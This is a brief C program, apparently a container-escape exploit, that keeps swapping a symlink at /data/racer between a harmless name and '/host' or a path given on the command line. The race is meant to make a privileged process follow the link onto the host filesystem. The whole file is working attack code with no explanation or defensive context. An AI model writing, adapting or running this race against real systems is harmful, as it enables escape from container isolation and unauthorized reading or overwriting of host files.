#define _GNU_SOURCE
#include <unistd.h>
#include <signal.h>

int main(int argc, char **argv) {
    const char *racer = "/data/racer";
    const char *tmp   = "/data/.racer_tmp";
    const char *safe  = "ds";
    const char *esc   = (argc > 1) ? argv[1] : "/host";

    signal(SIGPIPE, SIG_IGN);
    for (;;) {
        if (symlink(safe, tmp) == 0) rename(tmp, racer);
        if (symlink(esc,  tmp) == 0) rename(tmp, racer);
    }
}
